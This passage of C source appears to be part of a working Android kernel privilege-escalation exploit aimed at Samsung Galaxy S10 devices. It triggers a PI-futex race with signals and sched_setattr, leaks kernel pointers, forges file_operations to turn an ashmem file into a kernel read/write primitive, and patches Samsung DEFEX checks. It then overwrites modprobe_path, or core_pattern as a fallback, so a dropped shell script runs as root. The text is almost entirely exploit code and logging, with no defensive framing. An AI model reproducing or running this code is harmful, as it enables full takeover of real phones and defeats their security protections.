    /* modprobe_path = /data/local/tmp/m.sh */
    char mp[0x100];
    memset(mp, 0, sizeof(mp));
    strcpy(mp, "/data/local/tmp/m.sh");
    uint64_t modprobe = dir_addr(DIR_MODPROBE);
    w = cfg_rw(afd, modprobe, mp, sizeof(mp), 1);
    char chk[0x40];
    memset(chk, 0, sizeof(chk));
    cfg_rw(afd, modprobe, chk, 0x3f, 0);
    phy_log("[root] modprobe_path write=%d now=%s", w, chk);

    trigger_modprobe();
    sleep(2);
    if (access("/sdcard/root_ok", F_OK) != 0) {
        /* Fallback: core_pattern runs the same script on a child crash.
         * core_pattern is 128 bytes, so write exactly 0x80 bytes. */
        char cp[0x80];
        memset(cp, 0, sizeof(cp));
        strcpy(cp, "|/vendor/bin/toybox_vendor env /system/bin/sh /data/local/tmp/m.sh");
        uint64_t corep = dir_addr(DIR_CORE_PATTERN);
        w = cfg_rw(afd, corep, cp, sizeof(cp), 1);
        cfg_rw(afd, corep, chk, 0x3f, 0);
        phy_log("[root] core_pattern write=%d now=%s", w, chk);

        /* Crash a child. Do not wait for it: its core dump stays blocked
         * until the helper can run. */
        pid_t kid = trigger_core_pattern();
        phy_log("[root] crash child pid=%d (not reaped: its dump waits for the helper)",
                (int)kid);
        usleep(200000);
        int patched = 0;
        for (int i = 0; i < 8; i++) {
            patched += defex_patch_comm(afd, "sh");
            patched += defex_patch_comm(afd, "toybox_vendor");
            usleep(200000);
        }
        phy_log("[root] defex patched root tasks=%d; releasing helper", patched);

        /* Create /sdcard/go to release the helper script. */
        int gfd = open("/sdcard/go", O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
        phy_log("[root] go file created (fd=%d)", gfd);
        if (gfd >= 0) close(gfd);
        usleep(300000);
        for (int i = 0; i < 4; i++) {
            patched += defex_patch_comm(afd, "sh");
            patched += defex_patch_comm(afd, "toybox_vendor");
            usleep(300000);
        }
        phy_log("[root] post-release patches=%d", patched);
    }

    for (int i = 0; i < 50; i++) {
        if (access("/sdcard/root_ok", F_OK) == 0) break;
        msleep(100);
    }
    int fd = open("/sdcard/root_ok", O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        char rbuf[512];
        ssize_t n = read(fd, rbuf, sizeof(rbuf) - 1);
        close(fd);
        if (n > 0) { rbuf[n] = 0; phy_log("[root] root_id: %s", rbuf); }
        else phy_log("[root] root_ok empty n=%zd errno=%d", n, errno);
        phy_log("[root] root_ok exists=%d", access("/sdcard/root_ok", F_OK) == 0);
    } else {
        phy_log("[root] root_ok not present (errno=%d)", errno);
    }
}

/* ------------------------------------------------------------------ */
/* Main route                                                          */
/* ------------------------------------------------------------------ */
int run_s10_phy(uint64_t slide) {
    g_logfd = open("/data/local/tmp/phy_prog.log", O_WRONLY | O_CREAT | O_TRUNC | O_SYNC | O_CLOEXEC, 0666);
    g_slide = slide;
    g_text = LINK_TEXT_BASE + slide;
    g_dir = DIRECT_BASE | slide;
    phy_log("[phy] start slide=%llx", (unsigned long long)slide);

    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(0, &set);
    sched_setaffinity(0, sizeof(set), &set);

    int afd = open_ashmem_fd();
    if (afd < 0) return 2;
    int dupfd = fcntl(afd, F_DUPFD_CLOEXEC, 200);
    if (dupfd < 0) dupfd = afd;
    phy_log("[phy] ashmem fd=%d dup=%d", afd, dupfd);

    /* ---- Stage 1: leak struct file * of the ashmem file ---- */
    g_file_kptr = leak_file_ptr(afd);
    if (!g_file_kptr) {
        phy_log("[phy] ashmem file leak failed");
        return 3;
    }
    phy_log("[phy] ashmem file=%016llx", (unsigned long long)g_file_kptr);

    /* ---- Prepare pipe page and vmsplice the fake page ---- */
    uint8_t *buf = NULL;
    g_page_kptr = leak_vmsplice_page(afd, &buf);
    if (!g_page_kptr || !buf) {
        phy_log("[phy] page leak failed");
        return 5;
    }

    g_L = g_page_kptr + 0x618;
    g_R = g_page_kptr + 0x728;
    g_P = g_page_kptr + 0x830;
    phy_log("[phy] page=%016llx off_fops=31 fml=0 L=%llx R=%llx P=%llx",
            (unsigned long long)g_page_kptr,
            (unsigned long long)g_L, (unsigned long long)g_R, (unsigned long long)g_P);

    /* ---- Plant the fake objects in both candidate pages ---- */
    memset(buf, 0, 0x1000);
    for (int pg = 0; pg < 2; pg++) {
        uint8_t *p = buf + (size_t)pg * 0x1000;
        *(uint64_t *)(p + 0x620) = g_R;
        *(uint64_t *)(p + 0x628) = g_P;
        *(uint64_t *)(p + 0x630) = 0;
        *(uint64_t *)(p + 0x728) = 1;
        *(uint64_t *)(p + 0x768) = 0;
        *(uint64_t *)(p + 0x730) = 0;
        *(uint64_t *)(p + 0x738) = 0;
        *(uint64_t *)(p + 0x868) = g_L;
        *(uint64_t *)(p + 0x860) = 0;
        *(uint64_t *)(p + 0xc20) = 0;
        *(uint64_t *)(p + 0xc30) = 0;
        *(uint64_t *)(p + 0x618) = 0;
        /* fake file_operations at page+0x1f (copied to page+0x1f of both) */
        *(uint64_t *)(p + 0x1f) = 0;                    /* owner */
        *(uint64_t *)(p + 0x27) = 0;                    /* llseek */
        *(uint64_t *)(p + 0x2f) = 0;                    /* read (patched later) */
        *(uint64_t *)(p + 0x37) = text_addr(OFF_CONFIGFS_WRITE); /* write */
        *(uint64_t *)(p + 0x67) = text_addr(OFF_ASHMEM_IOCTL);
        *(uint64_t *)(p + 0x6f) = text_addr(OFF_ASHMEM_COMPAT);
        *(uint64_t *)(p + 0x77) = text_addr(OFF_ASHMEM_MMAP);
        *(uint64_t *)(p + 0x7f) = text_addr(OFF_ASHMEM_OPEN);
        *(uint64_t *)(p + 0x87) = 0;                    /* flush */
        *(uint64_t *)(p + 0x8f) = 0;                    /* release */
    }

    /* ---- Spray names for the signal handler ---- */
    uint64_t wpc = g_file_kptr + 0x20;
    uint64_t q   = g_page_kptr + 0x1f;
    uint64_t rl  = g_file_kptr + 0x44;
    memset(g_name1, 0x5a, sizeof(g_name1));
    memcpy(g_name1 + 0x28, &wpc, 8);
    memcpy(g_name1 + 0x30, &q, 8);
    memcpy(g_name1 + 0x38, &rl, 8);
    memcpy(g_name1 + 0x60, &g_L, 8);
    uint32_t tag = 0x11223344;
    memcpy(g_name1 + 0x68, &tag, 4);
    g_name1[0xf8] = 0;
    phy_log("[phy] plant fam=0 wpc=%016llx q=%016llx rl=%016llx",
            (unsigned long long)wpc, (unsigned long long)q, (unsigned long long)rl);

    /* ---- Slow-fault mapping used by the setxattr value copy ---- */
    int sfd = open("/data/local/tmp/.slowf", O_RDWR | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (sfd < 0) {
        phy_log("[SX] slowf open errno=%d", errno);
        return 6;
    }
    uint8_t slow_page[0x1000];
    memset(slow_page, 0x5a, sizeof(slow_page));
    for (uint64_t off = 0; off < 0x800000; off += 0x80000)
        (void)pwrite(sfd, slow_page, sizeof(slow_page), (off_t)off);
    fsync(sfd);
    posix_fadvise(sfd, 0, 0, POSIX_FADV_DONTNEED);
    void *slow = mmap(NULL, 0x10000, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (slow == MAP_FAILED) { close(sfd); return 6; }
    for (int i = 0; i < 16; i++) {
        void *m = mmap((uint8_t *)slow + (size_t)i * 0x1000, 0x1000,
                       PROT_READ, MAP_PRIVATE | MAP_FIXED, sfd, (off_t)i * 0x80000);
        if (m == MAP_FAILED) {
            phy_log("[SX] slow map failed errno=%d", errno);
            close(sfd);
            return 6;
        }
    }
    g_xattr_buf = (uint64_t)slow;
    posix_fadvise(sfd, 0, 0, POSIX_FADV_DONTNEED);
    close(sfd);
    uint8_t warm = 0x41;
    syscall(5, "/data/local/tmp", "user.warm", &warm, (size_t)1, 0);
    syscall(8, "/data/local/tmp", "user.warm", NULL, (size_t)0);
    phy_log("[SX] slow value=%p ready", slow);

    /* ---- Futex words in a separate anonymous page ---- */
    uint32_t *fw = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (fw == MAP_FAILED) return 7;
    f1 = fw;
    f2 = fw + 2;
    cyc = fw + 4;
    *f1 = 0; *f2 = 0; *cyc = 0;

    /* ---- Start threads ---- */
    pthread_t th;
    pthread_create(&th, NULL, o_fn, NULL);
    while (!atomic_load(&g_o_ready)) usleep(1000);
    pthread_create(&th, NULL, t_fn, NULL);
    pthread_create(&th, NULL, w_fn_sig, NULL);
    while (!atomic_load(&g_w_tid)) usleep(1000);

    atomic_store(&g_dance, 1);
    while (!atomic_load(&g_w_waiting)) usleep(1000);
    while (!atomic_load(&g_o_started)) usleep(1000);
    msleep(120);
    errno = 0;
    long fr = syscall(SYS_futex, f1, FUTEX_CMP_REQUEUE_PI, 1, 1, f2, 0);
    phy_log("[M] FCRQ=%ld/%d (want -1/35)", fr, errno);

    /* ---- Signal + sched_setattr punch ---- */
    pthread_create(&th, NULL, wd_fn, NULL);
    atomic_store(&g_sig_go, 1);
    errno = 0;
    long kr = syscall(SYS_tgkill, getpid(), atomic_load(&g_w_tid), SIGUSR1);
    phy_log("[SIG] tgkill=%ld/%d", kr, errno);
    struct timespec t0;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    while (!atomic_load(&g_planted)) {
        struct timespec now;
        clock_gettime(CLOCK_MONOTONIC, &now);
        long long el = (now.tv_sec - t0.tv_sec) * 1000000000LL +
                       (now.tv_nsec - t0.tv_nsec);
        if (el > 0x17d78401LL) break;
        __asm__ volatile("yield" ::: "memory");
    }
    if (!atomic_load(&g_planted)) {
        phy_log("[SIG] not planted");
        atomic_store(&g_fire_done, 1);
        park_forever();
    }
    if (g_use_msg) {
        msleep(2);
        phy_log("[MSG] pre-fire msg_ret=%ld/%d", g_sx_ret, g_sx_err);
    }
    if (g_use_sx) {
        msleep(1);
        phy_log("[SX] pre-fire sx_ret=%ld/%d", g_sx_ret, g_sx_err);
    }

    int nice = atomic_load(&g_w_nice) ? 0 : 19;
    struct {
        uint32_t size;
        uint32_t sched_policy;
        uint64_t sched_flags;
        int32_t sched_nice;
        uint32_t sched_priority;
        uint64_t sched_runtime;
        uint64_t sched_deadline;
        uint64_t sched_period;
    } attr;
    memset(&attr, 0, sizeof(attr));
    attr.size = 0x30;
    attr.sched_policy = 0;
    attr.sched_nice = nice;
    atomic_store(&g_w_nice, nice);
    errno = 0;
    long sr = syscall(SYS_sched_setattr, atomic_load(&g_w_tid), &attr, 0);
    atomic_store(&g_fire_done, 1);
    phy_log("[SIG] sched_setattr(%d,nice=%d)=%ld/%d",
            atomic_load(&g_w_tid), nice, sr, errno);

    uint64_t want = g_file_kptr + 0x20;
    uint64_t p1 = *(uint64_t *)(buf + 0x1f);
    uint64_t p2 = *(uint64_t *)(buf + 0x101f);
    int hit = (p1 == want || p2 == want);
    phy_log("[SIG] clobber p1=%016llx p2=%016llx ok=%d",
            (unsigned long long)p1, (unsigned long long)p2, hit);
    phy_log("[phy] fire ok=%d", hit);
    if (!hit) {
        phy_log("[phy] fire missed; parking");
        park_forever();
    }

    /* ---- Post-fire: repair file, install read slot, then use cfg_rw ---- */
    phy_log("[phy] post-fire [q]=%016llx [q+10]=%016llx want=%016llx/%016llx fd=%d",
            (unsigned long long)*(uint64_t *)(buf + 0x1f),
            (unsigned long long)*(uint64_t *)(buf + 0x2f),
            (unsigned long long)g_file_kptr, (unsigned long long)q, dupfd);

    errno = 0;
    int getfd = fcntl(dupfd, F_GETFD);
    int r1 = errno;
    errno = 0;
    int getfl = fcntl(dupfd, F_GETFL);
    phy_log("[D] fcntl(fd%d) getfd=%d/%d getfl=%d/%d",
            dupfd, getfd, r1, getfl, errno);

    int fresh = open_ashmem_fd();
    if (fresh >= 0) {
        uint8_t dummy[256];
        memset(dummy, 0, sizeof(dummy));
        errno = 0;
        long ir = syscall(SYS_ioctl, fresh, ASHMEM_SET_NAME, dummy);
        phy_log("[D] ioctl(fresh=%d,setname)=%ld/%d", fresh, ir, errno);
    }
    {
        uint8_t dummy[256];
        memset(dummy, 0, sizeof(dummy));
        errno = 0;
        long ir = syscall(SYS_ioctl, dupfd, ASHMEM_SET_NAME, dummy);
        phy_log("[D] ioctl(hijacked,setname)=%ld/%d", ir, errno);
    }

    /* Repair f_mode at file+0x44. */
    uint32_t fmode = 0x6001f;
    int fmode_ok = cfg_rw(dupfd, g_file_kptr + 0x44, &fmode, 4, 1);
    phy_log("[phy] repair f_mode=%d errno=%d", fmode_ok, errno);

    /* Install configfs_read_file at fake fops read slot (page+0x2f),
     * then clear the owner word (page+0x1f). */
    uint64_t cfg_read = text_addr(OFF_CONFIGFS_READ);
    int read_ok = cfg_rw(dupfd, g_page_kptr + 0x2f, &cfg_read, 8, 1);
    uint64_t zero64 = 0;
    int owner_ok = cfg_rw(dupfd, g_page_kptr + 0x1f, &zero64, 8, 1);
    phy_log("[phy] repair read=%d owner=%d errno=%d", read_ok, owner_ok, errno);
    if (!fmode_ok && !read_ok) {
        phy_log("[phy] hijack/physrw failed; parking");
        park_forever();
    }

    /* Read init_task.comm, tasks list, and selinux_enforcing. */
    uint64_t init_task = dir_addr(DIR_INIT_TASK);
    char comm[17];
    memset(comm, 0, sizeof(comm));
    int cr1 = cfg_rw(dupfd, init_task + 0x860, comm, 0x10, 0);
    if (cr1) comm[16] = 0;
    uint64_t next = 0, prev = 0;
    cfg_rw(dupfd, init_task + TASK_TASKS_OFF, &next, 8, 0);
    cfg_rw(dupfd, init_task + TASK_TASKS_OFF + 8, &prev, 8, 0);
    phy_log("[phy] init_task=%016llx comm(slid)=%.16s rc=%d next=%016llx prev=%016llx",
            (unsigned long long)init_task, comm, cr1,
            (unsigned long long)next, (unsigned long long)prev);

    uint8_t enf = 0xff;
    int er = cfg_rw(dupfd, dir_addr(DIR_SELINUX), &enf, 1, 0);
    phy_log("[phy] enforcing=%u (rc=%d)", (unsigned)enf, er);

    /* Drop the dangling PI-futex pointer left by the fire before any
     * PI walk can follow it (suspend/freezer does this). */
    char self_comm[17];
    memset(self_comm, 0, sizeof(self_comm));
    if (prctl(PR_GET_NAME, self_comm) != 0 || self_comm[0] == 0)
        snprintf(self_comm, sizeof(self_comm), "s10phy_new");
    int fixed = clear_pi_blocked_on(dupfd, self_comm);
    phy_log("[fix] cleared pi_blocked_on tasks=%d comm=%s", fixed, self_comm);

    install_root_new(dupfd);
    sleep(3);
    phy_log("[phy] done; parking");
    park_forever();
    return 0;
}
